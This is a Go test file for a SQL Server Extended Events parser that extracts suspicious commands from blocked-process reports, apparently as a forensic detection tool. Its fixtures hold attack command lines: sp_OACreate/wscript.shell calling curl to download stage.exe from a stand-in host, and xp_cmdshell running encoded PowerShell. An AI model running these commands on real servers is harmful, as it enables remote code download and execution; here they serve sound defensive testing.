package mssqlxe

import (
	"encoding/json"
	"strings"
	"testing"
)

func TestBlockedProcessReport_MultiSuspiciousSPIDs(t *testing.T) {
	xmlReport := `<queryProcessing>
  <blocked-process-report monitorLoop="100">
    <blocked-process>
      <process id="p1" spid="62" hostname="SRV-APP-01" clientapp="SQLCMD" hostpid="4120" loginname="sa" currentdbname="master">
        <inputbuf>EXEC sp_OACreate 'wscript.shell', @o OUT; EXEC sp_OAMethod @o, 'run', NULL, 'cmd.exe /c curl http://198.51.100.10/stage.exe -o C:\Windows\Temp\stage.exe'</inputbuf>
      </process>
    </blocked-process>
    <blocking-process>
      <process id="p2" spid="55" hostname="SRV-DB-01" clientapp="SSMS" hostpid="2200" loginname="CORP\dba" currentdbname="master">
        <inputbuf>SELECT 1</inputbuf>
      </process>
    </blocking-process>
  </blocked-process-report>
  <blocked-process-report monitorLoop="101">
    <blocked-process>
      <process id="p3" spid="62" hostname="SRV-APP-01" clientapp="SQLCMD" hostpid="4120" loginname="sa" currentdbname="master">
        <inputbuf>EXEC sp_OACreate 'wscript.shell', @o OUT; EXEC sp_OAMethod @o, 'run', NULL, 'cmd.exe /c curl http://198.51.100.10/stage.exe -o C:\Windows\Temp\stage.exe'</inputbuf>
      </process>
    </blocked-process>
    <blocking-process>
      <process id="p4" spid="79" hostname="SRV-PIVOT-02" clientapp="SqlClient" hostpid="8810" loginname="CORP\svc_sql" currentdbname="appdb">
        <inputbuf>EXEC xp_cmdshell 'powershell -enc AAAA'</inputbuf>
      </process>
    </blocking-process>
  </blocked-process-report>
</queryProcessing>`

	row, err := json.Marshal(map[string]any{
		"name":      "sp_server_diagnostics_component_result",
		"timestamp": "2026-04-01T10:15:00Z",
		"fields": map[string]string{
			"component_name": "query_processing",
			"data":           xmlReport,
		},
	})
	if err != nil {
		t.Fatal(err)
	}

	res, err := New().Parse(fixture(t, "system_health.xel.jsonl", string(row)+"\n"))
	if err != nil {
		t.Fatalf("Parse error: %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2 (2 unique suspicious SPIDs)", len(res.Events))
	}
	// Note: exportNote appends 1 extra raw coverage record, so len(Raw) == len(Events)+1.
	if len(res.Raw) < len(res.Events) {
		t.Fatalf("raw count %d < events %d", len(res.Raw), len(res.Events))
	}

	e0 := res.Events[0]
	if e0.User != "sa" || e0.Extra["sql_spid"] != "62" || e0.Extra["sql_client_hostname"] != "SRV-APP-01" ||
		e0.Extra["sql_client_app"] != "SQLCMD" || e0.Extra["sql_host_pid"] != "4120" || e0.Extra["sql_current_db"] != "master" {
		t.Errorf("unexpected e0 fields: user=%q extra=%+v", e0.User, e0.Extra)
	}
	if !strings.Contains(e0.CommandLine, "sp_OACreate") || e0.Extra["sql_blocked_inputbuf"] != e0.CommandLine {
		t.Errorf("unexpected e0 CommandLine=%q inputbuf=%q", e0.CommandLine, e0.Extra["sql_blocked_inputbuf"])
	}

	e1 := res.Events[1]
	if e1.User != `CORP\svc_sql` || e1.Extra["sql_spid"] != "79" || e1.Extra["sql_client_hostname"] != "SRV-PIVOT-02" ||
		e1.Extra["sql_client_app"] != "SqlClient" || e1.Extra["sql_host_pid"] != "8810" || e1.Extra["sql_current_db"] != "appdb" {
		t.Errorf("unexpected e1 fields: user=%q extra=%+v", e1.User, e1.Extra)
	}
	if !strings.Contains(e1.CommandLine, "xp_cmdshell") {
		t.Errorf("unexpected e1 CommandLine=%q", e1.CommandLine)
	}
	if e0.SourceReference == e1.SourceReference {
		t.Errorf("duplicate SourceReference: %q", e0.SourceReference)
	}
	if e0.ComputeDedupHash() == e1.ComputeDedupHash() {
		t.Errorf("distinct attacker SPIDs collapsed to same dedup hash")
	}
}

func TestBlockedProcessReport_XMLAndBenignUnchanged(t *testing.T) {
	xmlExport := `<RingBufferTarget>
  <event name="blocked_process_report" timestamp="2026-04-01T11:00:00Z">
    <data name="blocked_process"><value><blocked-process-report><blocked-process><process spid="88" hostname="SRV-DB-01" clientapp="SQLCMD" hostpid="500" loginname="sa" currentdbname="master"><inputbuf>SELECT * FROM OPENROWSET('SQLNCLI', 'Server=SRV-DB-01;', 'SELECT 1')</inputbuf></process></blocked-process></blocked-process-report></value></data>
  </event>
  <event name="blocked_process_report" timestamp="2026-04-01T11:01:00Z">
    <data name="blocked_process"><value><blocked-process-report><blocked-process><process spid="90" hostname="SRV-DB-01" loginname="appuser"><inputbuf>SELECT count(*) FROM dbo.Orders</inputbuf></process></blocked-process></blocked-process-report></value></data>
  </event>
</RingBufferTarget>`

	res, err := New().Parse(fixture(t, "blocked.xel.xml", xmlExport))
	if err != nil {
		t.Fatalf("Parse error: %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2", len(res.Events))
	}
	if !strings.Contains(res.Events[0].CommandLine, "OPENROWSET") || res.Events[0].User != "sa" || res.Events[0].Extra["sql_spid"] != "88" {
		t.Errorf("suspicious XML blocked_process not enriched: %+v", res.Events[0])
	}
	if res.Events[1].CommandLine != "" {
		t.Errorf("benign SELECT should not populate CommandLine: %q", res.Events[1].CommandLine)
	}
}
